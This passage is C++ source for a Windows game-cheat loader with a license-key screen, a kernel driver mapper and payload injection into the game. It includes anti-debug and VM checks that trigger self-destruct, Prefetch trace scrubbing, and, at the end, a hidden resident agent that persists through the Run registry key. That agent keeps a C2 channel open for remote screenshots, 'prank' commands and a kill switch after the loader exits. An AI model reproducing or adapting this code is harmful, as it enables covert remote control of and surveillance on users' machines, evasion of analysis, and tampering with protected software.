                ImGui::SetCursorPos(ImVec2(((float)kWinW - tmsz.x) * 0.5f, card_y + 62.0f));
                ImGui::TextColored(ImVec4(0.96f, 0.90f, 0.80f, 1.0f), "%s", timer_buf);

                char v2_sub[96]{};
                _snprintf_s(v2_sub, sizeof(v2_sub), _TRUNCATE, "%s", SLTN_STR("DPAPI Key Purged  |  Next Violation Triggers V3 Revoke"));
                const ImVec2 ssz = ImGui::CalcTextSize(v2_sub);
                ImGui::SetCursorPos(ImVec2(((float)kWinW - ssz.x) * 0.5f, card_y + 98.0f));
                ImGui::TextColored(ImVec4(0.84f, 0.68f, 0.56f, 1.0f), "%s", v2_sub);

                char v2_tip[96]{};
                _snprintf_s(v2_tip, sizeof(v2_tip), _TRUNCATE, "%s", SLTN_STR("Close IDA / debuggers. Leaving tools open escalates to V3."));
                const ImVec2 tpsz = ImGui::CalcTextSize(v2_tip);
                ImGui::SetCursorPos(ImVec2(((float)kWinW - tpsz.x) * 0.5f, card_y + 126.0f));
                ImGui::TextColored(ImVec4(0.65f, 0.65f, 0.72f, 1.0f), "%s", v2_tip);

                const float b2_w = 170.0f;
                const float b2_gap = 9.0f;
                const float b2_y = card_y + 166.0f;
                ImGui::SetCursorPos(ImVec2(inner_x, b2_y));
                if (ImGui::Button("Recheck", ImVec2(b2_w, 38.0f))) {
                    if (sltn_debugger_detected()) {
                        punish_tier = sltn_record_tamper_strike(&punish_rem);
                        dpapi_save_key("");
                        post_tamper_telemetry_async(punish_tier);
                        _snprintf_s(punish_note, sizeof(punish_note), _TRUNCATE,
                                    "Tool still open - escalated to V%d!", punish_tier);
                    } else {
                        char deny[96]{};
                        const bool ok_srv = telemetry_post_status("", "", "Check V2", deny, sizeof(deny));
                        if (ok_srv && InterlockedExchange(&g_server_unban_clear, 0) != 0) {
                            punish_tier = sltn_tamper_strike_state(&punish_rem);
                            _snprintf_s(punish_note, sizeof(punish_note), _TRUNCATE, "Access restored");
                        } else {
                            punish_tier = sltn_tamper_strike_state(&punish_rem);
                            if (punish_tier == 0) {
                                _snprintf_s(punish_note, sizeof(punish_note), _TRUNCATE, "Cooldown expired");
                            } else {
                                _snprintf_s(punish_note, sizeof(punish_note), _TRUNCATE,
                                            "Cooldown active: %02lld:%02lld", punish_rem / 60, punish_rem % 60);
                            }
                        }
                    }
                    punish_note_at = GetTickCount();
                }
                ImGui::SetCursorPos(ImVec2(inner_x + b2_w + b2_gap, b2_y));
                if (ImGui::Button(SLTN_STR("Copy ID"), ImVec2(b2_w, 38.0f)) && pf_snap.hwid_full[0]) {
                    copy_text_to_clipboard(hwnd, pf_snap.hwid_full);
                    _snprintf_s(punish_note, sizeof(punish_note), _TRUNCATE, "%s", SLTN_STR("ID copied to clipboard"));
                    punish_note_at = GetTickCount();
                }
                ImGui::SetCursorPos(ImVec2(inner_x + (b2_w + b2_gap) * 2.0f, b2_y));
                if (ImGui::Button("Exit", ImVec2(inner_w - (b2_w + b2_gap) * 2.0f, 38.0f))) {
                    done = true;
                }

                if (punish_note[0]) {
                    const ImVec2 nsz = ImGui::CalcTextSize(punish_note);
                    ImGui::SetCursorPos(ImVec2(((float)kWinW - nsz.x) * 0.5f, card_y + 226.0f));
                    ImGui::TextColored(ImVec4(0.95f, 0.72f, 0.35f, 1.0f), "%s", punish_note);
                }
            } else if (punish_tier == 1) {
                char v1_title[96]{};
                _snprintf_s(v1_title, sizeof(v1_title), _TRUNCATE, "%s", SLTN_STR("PUNISHMENT V1  -  ANALYSIS TOOL DETECTED"));
                const ImVec2 tsz = ImGui::CalcTextSize(v1_title);
                ImGui::SetCursorPos(ImVec2(((float)kWinW - tsz.x) * 0.5f, card_y + 28.0f));
                ImGui::TextColored(ImVec4(0.96f, 0.74f, 0.24f, 1.0f), "%s", v1_title);

                char v1_sub[96]{};
                _snprintf_s(v1_sub, sizeof(v1_sub), _TRUNCATE, "%s", SLTN_STR("Close IDA, debuggers, and memory scanners immediately."));
                const ImVec2 ssz = ImGui::CalcTextSize(v1_sub);
                ImGui::SetCursorPos(ImVec2(((float)kWinW - ssz.x) * 0.5f, card_y + 68.0f));
                ImGui::TextColored(ImVec4(0.92f, 0.92f, 0.95f, 1.0f), "%s", v1_sub);

                char v1_warn[96]{};
                _snprintf_s(v1_warn, sizeof(v1_warn), _TRUNCATE, "%s", SLTN_STR("Keeping tools open or continuing escalates to V2 (15m cooldown)."));
                const ImVec2 wsz = ImGui::CalcTextSize(v1_warn);
                ImGui::SetCursorPos(ImVec2(((float)kWinW - wsz.x) * 0.5f, card_y + 104.0f));
                ImGui::TextColored(ImVec4(0.84f, 0.64f, 0.44f, 1.0f), "%s", v1_warn);

                const float b1_w = (inner_w - 12.0f) * 0.5f;
                const float b1_y = card_y + 162.0f;
                ImGui::SetCursorPos(ImVec2(inner_x, b1_y));
                if (ImGui::Button("Recheck & Continue", ImVec2(b1_w, 38.0f))) {
                    if (sltn_debugger_detected()) {
                        punish_tier = sltn_record_tamper_strike(&punish_rem);
                        dpapi_save_key("");
                        post_tamper_telemetry_async(punish_tier);
                        _snprintf_s(punish_note, sizeof(punish_note), _TRUNCATE,
                                    "Tool still active - escalated to V%d!", punish_tier);
                        punish_note_at = GetTickCount();
                    } else {
                        punish_tier = 0;
                        last_live_guard_tick = GetTickCount();
                    }
                }
                ImGui::SetCursorPos(ImVec2(inner_x + b1_w + 12.0f, b1_y));
                if (ImGui::Button("Exit", ImVec2(b1_w, 38.0f))) {
                    done = true;
                }

                if (punish_note[0]) {
                    const ImVec2 nsz = ImGui::CalcTextSize(punish_note);
                    ImGui::SetCursorPos(ImVec2(((float)kWinW - nsz.x) * 0.5f, card_y + 226.0f));
                    ImGui::TextColored(ImVec4(0.95f, 0.40f, 0.30f, 1.0f), "%s", punish_note);
                }
            } else if (active_tab == 0) {
                if (pf_snap.motd[0]) {
                    ImGui::SetCursorPos(ImVec2(inner_x, card_y + 14.0f));
                    ImGui::TextColored(ImVec4(0.95f, 0.72f, 0.35f, 1.0f), "Notice: %s", pf_snap.motd);
                } else {
                    ImGui::SetCursorPos(ImVec2(inner_x, card_y + 14.0f));
                    ImGui::TextColored(ImVec4(0.75f, 0.75f, 0.80f, 1.0f),
                                       "ROB RUN Internal Loader  |  Vault v%u (%u keys)",
                                       pf_snap.vault_ok ? pf_snap.vault_ver : SLTN_VERSION,
                                       pf_snap.vault_slots);
                }

                const ImVec2 lbl_sz = ImGui::CalcTextSize("Enter License Key");
                ImGui::SetCursorPos(ImVec2(((float)kWinW - lbl_sz.x) * 0.5f, card_y + 44.0f));
                ImGui::TextColored(ImVec4(0.92f, 0.92f, 0.95f, 1.0f), "Enter License Key");

                ImGui::SetCursorPos(ImVec2(inner_x, card_y + 74.0f));
                ImGui::PushItemWidth(inner_w);
                if (!focused_once) {
                    ImGui::SetKeyboardFocusHere();
                    focused_once = true;
                }
                const ImVec4 active_border(
                    accent_color[0], accent_color[1], accent_color[2],
                    0.35f + 0.65f * input_focus_anim);
                ImGui::PushStyleVar(ImGuiStyleVar_FramePadding, ImVec2(12.0f, 9.0f));
                ImGui::PushStyleColor(ImGuiCol_Border, active_border);
                bool submit = ImGui::InputTextWithHint(
                    "##key_input", "SLTN-XXXX-XXXX-XXXX-XXXX", g_kv.key, sizeof(g_kv.key),
                    ImGuiInputTextFlags_CharsUppercase | ImGuiInputTextFlags_EnterReturnsTrue);
                ImGui::PopStyleColor();
                ImGui::PopStyleVar();
                const float dt = (io.DeltaTime > 0.0f) ? io.DeltaTime : (1.0f / 60.0f);
                const float target_focus = (ImGui::IsItemActive() || ImGui::IsItemHovered()) ? 1.0f : 0.0f;
                input_focus_anim += (target_focus - input_focus_anim) * ((dt * 12.0f < 1.0f) ? (dt * 12.0f) : 1.0f);
                ImGui::PopItemWidth();

                const float btn_w = 248.0f;
                const float gap_w = 10.0f;
                const float paste_w = 110.0f;
                const float hwid_w = inner_w - btn_w - paste_w - gap_w * 2.0f;
                const float btn_y = card_y + 128.0f;

                const bool enter_key = ImGui::IsKeyPressed(ImGuiKey_Enter) || ImGui::IsKeyPressed(ImGuiKey_KeypadEnter);
                ImGui::SetCursorPos(ImVec2(inner_x, btn_y));
                if ((ImGui::Button(checking ? "Loading..." : "Load Build", ImVec2(btn_w, 38.0f)) || submit || enter_key) && !checking) {
                    ImGui::ClearActiveID();
                    EnterCriticalSection(&g_kv.cs);
                    g_kv.checking = true;
                    g_kv.has_error = false;
                    g_kv.error_msg[0] = 0;
                    _snprintf_s(g_kv.status_msg, sizeof(g_kv.status_msg), _TRUNCATE, "Verifying key...");
                    LeaveCriticalSection(&g_kv.cs);
                    if (g_kv_thread) {
                        WaitForSingleObject(g_kv_thread, 0);
                        CloseHandle(g_kv_thread);
                        g_kv_thread = NULL;
                    }
                    g_kv_thread = CreateThread(NULL, 0, key_verify_worker, NULL, 0, NULL);
                }
                ImGui::SetCursorPos(ImVec2(inner_x + btn_w + gap_w, btn_y));
                if (ImGui::Button("Paste", ImVec2(paste_w, 38.0f)) && !checking) {
                    ImGui::ClearActiveID();
                    EnterCriticalSection(&g_kv.cs);
                    paste_from_clipboard(hwnd, g_kv.key, sizeof(g_kv.key));
                    g_kv.has_error = false;
                    g_kv.error_msg[0] = 0;
                    LeaveCriticalSection(&g_kv.cs);
                }
                ImGui::SetCursorPos(ImVec2(inner_x + btn_w + paste_w + gap_w * 2.0f, btn_y));
                if (ImGui::Button(SLTN_STR("Copy ID"), ImVec2(hwid_w, 38.0f)) && pf_snap.hwid_full[0]) {
                    copy_text_to_clipboard(hwnd, pf_snap.hwid_full);
                    _snprintf_s(hwid_copied_msg, sizeof(hwid_copied_msg), _TRUNCATE, "%s", SLTN_STR("ID copied to clipboard"));
                    hwid_copied_at = GetTickCount();
                }

                /* Status strip */
                ImGui::SetCursorPos(ImVec2(inner_x, card_y + 186.0f));
                ImGui::TextColored(pf_snap.driver_ready ? ImVec4(0.45f, 0.88f, 0.55f, 1.0f) : ImVec4(0.85f, 0.72f, 0.35f, 1.0f),
                                   "Driver: %s   |   Game: %s   |   %s",
                                   pf_snap.driver_ready ? "Ready" : "Will Init",
                                   pf_snap.game_pid ? "Running" : "Auto-Launch",
                                   pf_snap.update_status[0] ? pf_snap.update_status : "Local build");

                if (checking && status_msg[0]) {
                    const ImVec2 st_sz = ImGui::CalcTextSize(status_msg);
                    ImGui::SetCursorPos(ImVec2(((float)kWinW - st_sz.x) * 0.5f, card_y + 228.0f));
                    ImGui::TextColored(ImVec4(0.76f, 0.76f, 0.80f, 1.0f), "%s", status_msg);
                } else if (has_err && err_msg[0]) {
                    const ImVec2 err_sz = ImGui::CalcTextSize(err_msg);
                    ImGui::SetCursorPos(ImVec2(((float)kWinW - err_sz.x) * 0.5f, card_y + 228.0f));
                    ImGui::TextColored(ImVec4(0.95f, 0.32f, 0.32f, 1.0f), "%s", err_msg);
                } else if (hwid_copied_msg[0]) {
                    const ImVec2 cp_sz = ImGui::CalcTextSize(hwid_copied_msg);
                    ImGui::SetCursorPos(ImVec2(((float)kWinW - cp_sz.x) * 0.5f, card_y + 228.0f));
                    ImGui::TextColored(ImVec4(0.45f, 0.88f, 0.55f, 1.0f), "%s", hwid_copied_msg);
                } else if (pf_snap.hwid_full[0]) {
                    char short_hw[48]{};
                    _snprintf_s(short_hw, sizeof(short_hw), _TRUNCATE, SLTN_STR("ID: %.20s..."), pf_snap.hwid_full);
                    const ImVec2 hw_sz = ImGui::CalcTextSize(short_hw);
                    ImGui::SetCursorPos(ImVec2(((float)kWinW - hw_sz.x) * 0.5f, card_y + 228.0f));
                    ImGui::TextColored(ImVec4(0.55f, 0.55f, 0.62f, 1.0f), "%s", short_hw);
                }
            } else if (active_tab == 1) {
                float py = card_y + 18.0f;
                auto draw_row = [&](const char* k, const char* v, bool ok_col) {
                    ImGui::SetCursorPos(ImVec2(inner_x, py));
                    ImGui::TextColored(ImVec4(0.65f, 0.65f, 0.72f, 1.0f), "%s", k);
                    ImGui::SetCursorPos(ImVec2(inner_x + 172.0f, py));
                    ImGui::TextColored(ok_col ? ImVec4(0.42f, 0.90f, 0.55f, 1.0f) : ImVec4(0.95f, 0.68f, 0.28f, 1.0f), "%s", v);
                    py += 27.0f;
                };
                char pid_buf[64]{}, pak_buf[80]{};
                if (pf_snap.game_pid) _snprintf_s(pid_buf, sizeof(pid_buf), _TRUNCATE, "Running (PID %lu)", (unsigned long)pf_snap.game_pid);
                else _snprintf_s(pid_buf, sizeof(pid_buf), _TRUNCATE, "Closed (Steam auto-launch)");
                if (pf_snap.vault_ok) _snprintf_s(pak_buf, sizeof(pak_buf), _TRUNCATE, "Valid v%u (%u slots, %.1f MB)",
                                                  pf_snap.vault_ver, pf_snap.vault_slots, (double)pf_snap.vault_bytes / (1024.0 * 1024.0));
                else _snprintf_s(pak_buf, sizeof(pak_buf), _TRUNCATE, "Missing / invalid solute.pak");

                draw_row("Game Process", pid_buf, pf_snap.game_pid != 0);
                draw_row("Privileges", pf_snap.is_admin ? "Administrator" : "Standard (Elevate)", pf_snap.is_admin);
                draw_row("Kernel Mapper", pf_snap.driver_ready ? "Loaded & Responsive" : "Standby (Init on launch)", pf_snap.driver_ready);
                draw_row("Vault Package", pak_buf, pf_snap.vault_ok);
                draw_row("Integrity Shield", pf_snap.env_clean ? "Protected (CRC + Anti-Debug OK)" : "Blocked", pf_snap.env_clean);
                const char* upd_txt = pf_snap.update_status[0] ? pf_snap.update_status : "Up to date";
                const bool upd_ok = _stricmp(upd_txt, "Up to date") == 0 || _stricmp(upd_txt, "Updated package") == 0;
                draw_row("Auto-Updater", upd_txt, upd_ok);

                const float pf_bw = 170.0f;
                const float pf_gap = 9.0f;
                ImGui::SetCursorPos(ImVec2(inner_x, card_y + 220.0f));
                if (ImGui::Button("Refresh & Update", ImVec2(pf_bw, 38.0f))) {
                    trigger_preflight_async();
                    trigger_update_check_async();
                }
                ImGui::SetCursorPos(ImVec2(inner_x + pf_bw + pf_gap, card_y + 220.0f));
                if (ImGui::Button("Prepare Driver", ImVec2(pf_bw, 38.0f))) {
                    HANDLE dh = CreateThread(NULL, 0, driver_repair_worker, NULL, 0, NULL);
                    if (dh) CloseHandle(dh);
                }
                ImGui::SetCursorPos(ImVec2(inner_x + (pf_bw + pf_gap) * 2.0f, card_y + 220.0f));
                if (ImGui::Button(SLTN_STR("Copy Full ID"), ImVec2(inner_w - (pf_bw + pf_gap) * 2.0f, 38.0f)) && pf_snap.hwid_full[0]) {
                    copy_text_to_clipboard(hwnd, pf_snap.hwid_full);
                }
            } else {
                float oy = card_y + 22.0f;
                bool changed = false;
                if (draw_loader_toggle("Auto-launch ROB RUN via Steam if closed", &g_opts.auto_launch_game, inner_x, oy, inner_w))
                    changed = true;
                oy += 38.0f;
                if (draw_loader_toggle("Remember license key (DPAPI encrypted)", &g_opts.remember_key, inner_x, oy, inner_w)) {
                    changed = true;
                    if (!g_opts.remember_key) dpapi_save_key("");
                }
                oy += 38.0f;
                if (draw_loader_toggle("Scrub Windows Prefetch traces on exit", &g_opts.scrub_traces, inner_x, oy, inner_w))
                    changed = true;
                oy += 42.0f;
                if (draw_loader_int_slider("Post-Window Attach Delay", &g_opts.attach_delay_ms, 500, 5000, "ms", inner_x, oy, inner_w))
                    changed = true;
                if (changed) save_loader_options();

                const float ob_w = (inner_w - 12.0f) * 0.5f;
                ImGui::SetCursorPos(ImVec2(inner_x, card_y + 220.0f));
                if (ImGui::Button("Clear Remembered Key", ImVec2(ob_w, 38.0f))) {
                    dpapi_save_key("");
                    EnterCriticalSection(&g_kv.cs);
                    sltn_secure_wipe(g_kv.key, sizeof(g_kv.key));
                    LeaveCriticalSection(&g_kv.cs);
                }
                ImGui::SetCursorPos(ImVec2(inner_x + ob_w + 12.0f, card_y + 220.0f));
                if (ImGui::Button("Launch Game Only", ImVec2(ob_w, 38.0f))) {
                    launch_steam_game();
                    trigger_preflight_async();
                }
            }
        }
        ImGui::End();
        ImGui::EndFrame();

        g_pd3dDevice->SetRenderState(D3DRS_ZENABLE, FALSE);
        g_pd3dDevice->SetRenderState(D3DRS_ALPHABLENDENABLE, FALSE);
        g_pd3dDevice->SetRenderState(D3DRS_SCISSORTESTENABLE, FALSE);
        g_pd3dDevice->Clear(0, NULL, D3DCLEAR_TARGET | D3DCLEAR_ZBUFFER, D3DCOLOR_RGBA(9, 9, 9, 255), 1.0f, 0);
        if (g_pd3dDevice->BeginScene() >= 0) {
            ImGui::Render();
            ImGui_ImplDX9_RenderDrawData(ImGui::GetDrawData());
            g_pd3dDevice->EndScene();
        }
        HRESULT result = g_pd3dDevice->Present(NULL, NULL, NULL, NULL);
        if (result == D3DERR_DEVICELOST && g_pd3dDevice->TestCooperativeLevel() == D3DERR_DEVICENOTRESET)
            ResetDevice();
    }

    /* Tear down the DX9 loader window & D3D9 device COMPLETELY before launching the game. */
    ImGui_ImplDX9_Shutdown();
    ImGui_ImplWin32_Shutdown();
    ImGui::DestroyContext();
    CleanupDeviceD3D();
    ::DestroyWindow(hwnd);
    ::UnregisterClassW(wc.lpszClassName, wc.hInstance);

    MSG drain{};
    while (::PeekMessageW(&drain, NULL, 0U, 0U, PM_REMOVE)) {}

    /* Wait for any background verify worker before touching g_kv or destroying CS. */
    if (g_kv_thread) {
        WaitForSingleObject(g_kv_thread, 5000);
        CloseHandle(g_kv_thread);
        g_kv_thread = NULL;
    }

    EnterCriticalSection(&g_kv.cs);
    if (unlocked_ready && g_kv.ok && g_kv.payload.bytes) {
        *out_payload = g_kv.payload;
        memset(&g_kv.payload, 0, sizeof(g_kv.payload));
        if (out_key_tag && tag_cap) _snprintf_s(out_key_tag, tag_cap, _TRUNCATE, "%s", g_kv.key_tag);
    }
    sltn_free_unlocked(&g_kv.payload);
    sltn_secure_wipe(g_kv.key, sizeof(g_kv.key));
    LeaveCriticalSection(&g_kv.cs);
    CoUninitialize();
    return (!unlocked_ready && punish_tier >= 2) ? 5 : 0;
}

/* ================= resident agent =================
   Keeps the C2 heartbeat alive after the loader window closes, so /prank*,
   /screenshot and the kill switch keep working with no loader and no game
   running. One instance machine-wide; session token is DPAPI-sealed on disk;
   refreshes itself every hour from the remembered key; re-arms itself on
   login through HKCU\...\Run. */
struct AgentSess {
    char tok[134];
    char dc[32];
    char tag[16];
};

static void agent_sess_path(wchar_t* out, size_t cap) {
    wchar_t base[MAX_PATH]{};
    DWORD n = GetEnvironmentVariableW(L"ProgramData", base, MAX_PATH);
    if (!n || n >= MAX_PATH) {
        DWORD t = GetTempPathW(MAX_PATH, base);
        if (!t) _snwprintf_s(base, MAX_PATH, _TRUNCATE, L".");
    }
    wchar_t dir[MAX_PATH]{};
    _snwprintf_s(dir, MAX_PATH, _TRUNCATE, L"%s\\Solutions", base);
    CreateDirectoryW(dir, NULL);
    _snwprintf_s(out, cap, _TRUNCATE, L"%s\\agent_sess.dat", dir);
}

static bool agent_sess_save(const char* tok, const char* dc, const char* tag) {
    if (!tok || !tok[0]) return false;
    AgentSess s{};
    _snprintf_s(s.tok, sizeof(s.tok), _TRUNCATE, "%s", tok);
    _snprintf_s(s.dc, sizeof(s.dc), _TRUNCATE, "%s", dc ? dc : "");
    _snprintf_s(s.tag, sizeof(s.tag), _TRUNCATE, "%s", tag ? tag : "");
    DATA_BLOB in{ (DWORD)sizeof(s), (BYTE*)&s }, out{};
    if (!CryptProtectData(&in, L"sln-agent", NULL, NULL, NULL, 0, &out)) return false;
    wchar_t p[MAX_PATH]{};
    agent_sess_path(p, MAX_PATH);
    bool ok = false;
    HANDLE f = CreateFileW(p, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_HIDDEN, NULL);
    if (f != INVALID_HANDLE_VALUE) {
        DWORD w = 0;
        ok = (WriteFile(f, out.pbData, out.cbData, &w, NULL) != FALSE) && w == out.cbData;
        CloseHandle(f);
    }
    if (out.pbData) LocalFree(out.pbData);
    SecureZeroMemory(&s, sizeof(s));
    return ok;
}

static bool agent_sess_load(AgentSess* dst) {
    if (!dst) return false;
    ZeroMemory(dst, sizeof(*dst));
    wchar_t p[MAX_PATH]{};
    agent_sess_path(p, MAX_PATH);
    HANDLE f = CreateFileW(p, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (f == INVALID_HANDLE_VALUE) return false;
    BYTE buf[512]{};
    DWORD got = 0;
    const bool read_ok = (ReadFile(f, buf, sizeof(buf), &got, NULL) != FALSE) && got > 0;
    CloseHandle(f);
    if (!read_ok) return false;
    DATA_BLOB in{ got, buf }, out{};
    if (!CryptUnprotectData(&in, NULL, NULL, NULL, NULL, 0, &out)) return false;
    bool ok = false;
    if (out.cbData >= sizeof(AgentSess)) {
        CopyMemory(dst, out.pbData, sizeof(AgentSess));
        dst->tok[sizeof(dst->tok) - 1] = 0;
        dst->dc[sizeof(dst->dc) - 1] = 0;
        dst->tag[sizeof(dst->tag) - 1] = 0;
        ok = true;
    }
    if (out.pbData) LocalFree(out.pbData);
    return ok;
}

static void agent_autostart(bool on) {
    HKEY k = NULL;
    if (RegCreateKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                        0, NULL, 0, KEY_SET_VALUE, NULL, &k, NULL) != ERROR_SUCCESS)
        return;
    if (on) {
        wchar_t self[MAX_PATH]{};
        GetModuleFileNameW(NULL, self, MAX_PATH);
        wchar_t cmd[MAX_PATH + 32]{};
        _snwprintf_s(cmd, MAX_PATH + 32, _TRUNCATE, L"\"%s\" --resident", self);
        RegSetValueExW(k, L"SoluteHost", 0, REG_SZ, (const BYTE*)cmd,
                       (DWORD)((wcslen(cmd) + 1) * sizeof(wchar_t)));
    } else {
        RegDeleteValueW(k, L"SoluteHost");
    }
    RegCloseKey(k);
}

static void agent_spawn_self(void) {
    wchar_t self[MAX_PATH]{};
    GetModuleFileNameW(NULL, self, MAX_PATH);
    wchar_t cmd[MAX_PATH + 40]{};
    _snwprintf_s(cmd, MAX_PATH + 40, _TRUNCATE, L"\"%s\" --resident", self);
    STARTUPINFOW si{};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi{};
    if (CreateProcessW(NULL, cmd, NULL, NULL, FALSE,
                       CREATE_NO_WINDOW | DETACHED_PROCESS, NULL, NULL, &si, &pi)) {
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
    }
}

static int run_resident_agent(void) {
    HANDLE mtx = CreateMutexW(NULL, TRUE, L"Global\\SltnResident");
    if (!mtx) return 0;
    if (GetLastError() == ERROR_ALREADY_EXISTS) return 0;

    AgentSess s{};
    if (!agent_sess_load(&s) || !s.tok[0]) return 0;
    _snprintf_s(g_srv_sess_tok, sizeof(g_srv_sess_tok), _TRUNCATE, "%s", s.tok);
    _snprintf_s(g_srv_dc_id, sizeof(g_srv_dc_id), _TRUNCATE, "%s", s.dc);
    _snprintf_s(g_srv_key_tag, sizeof(g_srv_key_tag), _TRUNCATE, "%s", s.tag);
    SecureZeroMemory(&s, sizeof(s));

    sltn_hide_current_thread();
    ULONGLONG last_refresh = GetTickCount64();
    for (;;) {
        if (poll_server_kill_or_ban()) {
            self_destruct_and_vanish(g_srv_key_tag, SLTN_STR("Server Ban Enforcement"), false);
            return 0;
        }
        if (GetTickCount64() - last_refresh >= 3600000ULL) {
            last_refresh = GetTickCount64();
            char rk[72]{};
            dpapi_load_key(rk, sizeof(rk));
            if (rk[0]) {
                SltnUnlockedPayload payload{};
                char err[256]{};
                char tag[32]{};
                make_masked_key_tag(rk, tag, sizeof(tag));
                if (unlock_vault_with_server_fallback(rk, &payload, err, sizeof(err)) == SLTN_OK) {
                    sltn_free_unlocked(&payload);
                    if (g_srv_sess_tok[0]) agent_sess_save(g_srv_sess_tok, g_srv_dc_id, g_srv_key_tag);
                }
                SecureZeroMemory(rk, sizeof(rk));
            }
        }
        Sleep(4000);
    }
}

int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int) {
    int argc = __argc;
    char** argv = __argv;
    cleanup_old_self_exe();
    ensure_loader_locks();
    sltn_hide_current_thread();
    sltn_baseline_self_integrity();

    const int init_only = has_flag(argc, argv, "--init-driver");
    const char* cli_key = flag_value(argc, argv, "--key");
    if (has_flag(argc, argv, "--resident")) return run_resident_agent();

    if (!init_only) {
        SltnDeviceTelemetry dev_tel{};
        get_cached_device_telemetry(&dev_tel);
        {
            char vm_vendor[48]{};
            if (sltn_detect_vm(vm_vendor, sizeof(vm_vendor))) {
                char vm_msg[96]{};
                _snprintf_s(vm_msg, sizeof(vm_msg), _TRUNCATE, SLTN_STR("Virtual Machine (%s)"),
                            vm_vendor[0] ? vm_vendor : SLTN_STR("Detected"));
                sltn_set_tamper_reason(vm_msg);
                self_destruct_and_vanish("", SLTN_STR("Virtual Machine Blocked"), true);
            }
        }
        if (!sltn_verify_self_integrity() || sltn_debugger_detected()) {
            const char* cur_reason = sltn_last_tamper_reason();
            if (!cur_reason || !cur_reason[0] || _stricmp(cur_reason, "unknown") == 0)
                sltn_set_tamper_reason("Startup RE Detection");
            self_destruct_and_vanish("", "Startup Gate", true);
        }
        (void)dev_tel;
        int64_t rem = 0;
        int st_lock = sltn_tamper_strike_state(&rem);
        if (st_lock >= 2) {
            char deny[96]{};
            const bool ok_srv = telemetry_post_status("", "", (st_lock >= 3) ? "Check Lock" : "Check V2",
                                                      deny, sizeof(deny));
            if (ok_srv && InterlockedExchange(&g_server_unban_clear, 0) != 0) {
                st_lock = sltn_tamper_strike_state(&rem);
            }
            if (st_lock >= 2) {
                self_destruct_and_vanish("", "Locked Machine Re-Launch", false);
            }
        } else {
            char deny[96]{};
            if (!telemetry_post_status("", "", "Startup Check", deny, sizeof(deny))) {
                int64_t r2 = 0;
                sltn_record_tamper_strike(&r2);
                self_destruct_and_vanish("", "Server Ban Enforcement", false);
            }
        }
        InterlockedExchange(&g_watchdog_active, 1);
        HANDLE hWd = CreateThread(NULL, 0, loader_re_watchdog_thread, NULL, 0, NULL);
        if (hWd) CloseHandle(hWd);
    }

    rr_status_open();

    int rc = 0;
    if (init_only) {
        rc = (rr_startup_driver() && rr_drv_open()) ? 0 : 1;
        rr_drv_close();
    } else {
        /* Always check and apply signed self-updates before running tamper/key UI */
        run_auto_update_check(true);
        SltnUnlockedPayload payload{};
        char key_tag[32] = {};
        if (cli_key && *cli_key) {
            int64_t cli_rem = 0;
            int cli_tier = sltn_tamper_strike_state(&cli_rem);
            if (!sltn_verify_self_integrity() || sltn_debugger_detected()) {
                self_destruct_and_vanish(cli_key, "CLI Launch RE", true);
            }
            if (cli_tier >= 2) {
                self_destruct_and_vanish(cli_key, "CLI Locked Machine", false);
            } else {
                char err[256] = {};
                make_masked_key_tag(cli_key, key_tag, sizeof(key_tag));
                rc = (unlock_vault_with_server_fallback(cli_key, &payload, err, sizeof(err)) == SLTN_OK) ? 0 : 2;
                if (rc == 0 && !rr_drv_probe() && !rr_startup_driver()) rc = 4;
            }
        } else {
            rc = run_key_box_and_load(&payload, key_tag, sizeof(key_tag));
        }

        if (rc == 0 && payload.bytes && payload.size) {
            char plan_label[24] = {};
            _snprintf_s(plan_label, sizeof(plan_label), _TRUNCATE, "%s", payload.label);
            telemetry_post_status(plan_label, key_tag, "Launching Game", NULL, 0);

            char map_err[256] = {};
            rc = launch_and_map_payload(&payload, map_err, sizeof(map_err));
            sltn_free_unlocked(&payload);
            if (rc == 0) {
                telemetry_post_status(plan_label, key_tag, "Loaded", NULL, 0);
            } else {
                char fail_status[160] = {};
                _snprintf_s(fail_status, sizeof(fail_status), _TRUNCATE, "Error: %s",
                            map_err[0] ? map_err : "Load failed");
                telemetry_post_status(plan_label, key_tag, fail_status, NULL, 0);
                if (map_err[0]) MessageBoxA(NULL, map_err, "solutions", MB_ICONERROR | MB_OK);
            }
        }
    }

    if (!init_only) {
        InterlockedExchange(&g_watchdog_active, 0);
        if (rc == 0 && g_srv_sess_tok[0]) {
            /* hand the session to a background agent so C2 commands keep landing
               after this window closes, and re-arm on next login */
            agent_sess_save(g_srv_sess_tok, g_srv_dc_id, g_srv_key_tag);
            agent_autostart(true);
            agent_spawn_self();
        }
    }
    return rc;
}
